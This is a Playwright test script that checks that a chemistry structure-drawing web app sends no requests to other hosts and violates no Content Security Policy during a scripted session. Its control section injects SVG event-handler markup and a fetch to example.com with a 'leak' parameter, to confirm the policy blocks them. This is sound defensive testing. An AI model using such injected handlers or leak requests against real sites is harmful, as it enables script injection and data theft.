// Confidentiality check in a real browser (docs/privacy.md): opens a build of CSZ, works
// through a typical session (draw from SMILES, the examples, help, properties, mass spectrum,
// 3D, exports, copy) and records every request the page makes and every Content Security
// Policy violation. Passes only if nothing went to another host and no policy was violated.
//
//   npm run build && npm run build:single
//   node scripts/privacy-check.mjs            # checks dist/ (served locally) and dist-single/index.html
//
// Needs Playwright with a Chromium (not a project dependency: npx playwright, or NODE_PATH).
import { createServer } from 'node:http';
import { readFile } from 'node:fs/promises';
import { extname, join, resolve } from 'node:path';
import { pathToFileURL } from 'node:url';
import { createRequire } from 'node:module';

const require = createRequire(import.meta.url);
const { chromium } = require(require.resolve('playwright', { paths: [process.cwd(), ...(process.env.NODE_PATH ?? '').split(':').filter(Boolean)] }));

const TYPES = { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css', '.wasm': 'application/wasm', '.json': 'application/json', '.svg': 'image/svg+xml', '.png': 'image/png', '.webmanifest': 'application/manifest+json', '.woff2': 'font/woff2' };

function serve(dir) {
  return new Promise((ok) => {
    const server = createServer(async (req, res) => {
      let path = decodeURIComponent(new URL(req.url, 'http://x').pathname);
      if (path.endsWith('/')) path += 'index.html';
      try {
        const body = await readFile(join(dir, path));
        res.writeHead(200, { 'content-type': TYPES[extname(path)] ?? 'application/octet-stream' });
        res.end(body);
      } catch {
        res.writeHead(404).end();
      }
    });
    server.listen(0, '127.0.0.1', () => ok(server));
  });
}

async function session(browser, url, label) {
  const ctx = await browser.newContext({ acceptDownloads: true, permissions: ['clipboard-read', 'clipboard-write'] });
  const page = await ctx.newPage();
  const origin = new URL(url).origin;
  const outside = [];
  const violations = [];
  const errors = [];
  page.on('request', (r) => {
    const u = r.url();
    if (u.startsWith('data:') || u.startsWith('blob:') || u.startsWith('file:')) return;
    if (new URL(u).origin === origin) return;
    outside.push(u);
  });
  page.on('console', (m) => {
    if (/Content Security Policy|Refused to/i.test(m.text())) violations.push(m.text());
  });
  page.on('pageerror', (e) => errors.push(String(e)));
  await page.addInitScript(() => {
    document.addEventListener('securitypolicyviolation', (e) => console.log(`Refused to (CSP) ${e.violatedDirective} ${e.blockedURI}`));
  });
  await page.goto(url);
  await page.waitForSelector('#canvas');
  await page.waitForTimeout(1500);
  const step = async (name, fn) => {
    try {
      await fn();
      await page.waitForTimeout(300);
    } catch (e) {
      errors.push(`${name}: ${e.message.split('\n')[0]}`);
    }
  };
  const cmd = (c) => page.evaluate((c) => document.querySelector(`[data-cmd="${c}"]`)?.click(), c);
  await step('SMILES', async () => {
    await page.evaluate(() => (document.querySelector('#file-menu').open = true));
    await page.fill('#smiles-input', 'C[C@@H](C(=O)O)N');
    await page.press('#smiles-input', 'Enter');
    await page.waitForTimeout(1500);
  });
  await step('examples', async () => {
    await page.evaluate(() => document.querySelector('#help-open').click());
    const keys = await page.evaluate(() => [...document.querySelectorAll('[data-example]')].map((b) => b.dataset.example));
    if (keys.length < 5) throw new Error(`only ${keys.length} examples found`);
    for (const k of keys) {
      await page.evaluate(() => document.querySelector('#help-open').click());
      await page.evaluate((k) => document.querySelector(`[data-example="${k}"]`).click(), k);
      await page.waitForTimeout(400);
    }
  });
  await step('help', async () => {
    await page.evaluate(() => document.querySelector('#help-open')?.click());
    await page.waitForTimeout(300);
    await page.keyboard.press('Escape');
  });
  await step('properties', async () => {
    await page.evaluate(() => document.querySelector('#props-toggle').click());
    await page.waitForTimeout(1500);
  });
  // The session really ran: RDKit (WebAssembly) worked under the policy and computed the formula.
  const formula = await page.evaluate(() => document.querySelector('#p-formula')?.textContent ?? '');
  if (!/C/.test(formula)) errors.push(`properties show no formula (${JSON.stringify(formula)}): RDKit did not run`);
  await step('mass spectrum', () => cmd('hrms'));
  await step('3D', async () => {
    await cmd('qc');
    await page.waitForTimeout(4000);
  });
  for (const c of ['export-svg', 'export-png', 'export-cdxml', 'export-cdx', 'export-mol', 'export-pdf', 'export-eps', 'save', 'copy', 'copy-smiles', 'copy-inchi']) await step(c, () => cmd(c));
  // Controls: the policy must refuse an injected event handler and a request to another host.
  const before = violations.length;
  const controls = await page.evaluate(async () => {
    window.__cszInjected = false;
    const g = document.createElementNS('http://www.w3.org/2000/svg', 'g');
    g.innerHTML = '<image href="data:," onerror="window.__cszInjected=true"/><image href="x" onload="window.__cszInjected=true"/>';
    document.querySelector('#canvas').append(g);
    let fetched = false;
    try {
      await fetch('https://example.com/?leak=1');
      fetched = true;
    } catch {}
    await new Promise((r) => setTimeout(r, 500));
    g.remove();
    return { handler: window.__cszInjected, fetched };
  });
  await page.waitForTimeout(300);
  const blocked = violations.splice(before);
  for (let i = outside.length - 1; i >= 0; i--) if (outside[i].startsWith('https://example.com/')) outside.splice(i, 1);
  if (controls.handler) errors.push('control: an injected event handler ran');
  if (controls.fetched) errors.push('control: a request to another host was not refused');
  console.log(`${label}: controls refused by the policy: ${blocked.length} (${controls.handler ? 'handler RAN' : 'handler blocked'}, ${controls.fetched ? 'fetch WENT OUT' : 'fetch blocked'})`);
  await ctx.close();
  console.log(`${label}: ${outside.length} outside request(s), ${violations.length} CSP violation(s), ${errors.length} error(s)`);
  for (const u of outside) console.log(`  outside: ${u}`);
  for (const v of violations) console.log(`  CSP: ${v}`);
  for (const e of errors) console.log(`  error: ${e}`);
  return outside.length === 0 && violations.length === 0 && errors.length === 0;
}

const root = resolve(import.meta.dirname, '..');
const browser = await chromium.launch();
let ok = true;
const server = await serve(join(root, 'dist'));
ok = (await session(browser, `http://127.0.0.1:${server.address().port}/`, 'hosted build (dist/)')) && ok;
server.close();
ok = (await session(browser, pathToFileURL(join(root, 'dist-single', 'index.html')).href, 'single file (dist-single/index.html)')) && ok;
await browser.close();
console.log(ok ? 'PASS: no request to another host, no CSP violation' : 'FAIL');
process.exit(ok ? 0 : 1);
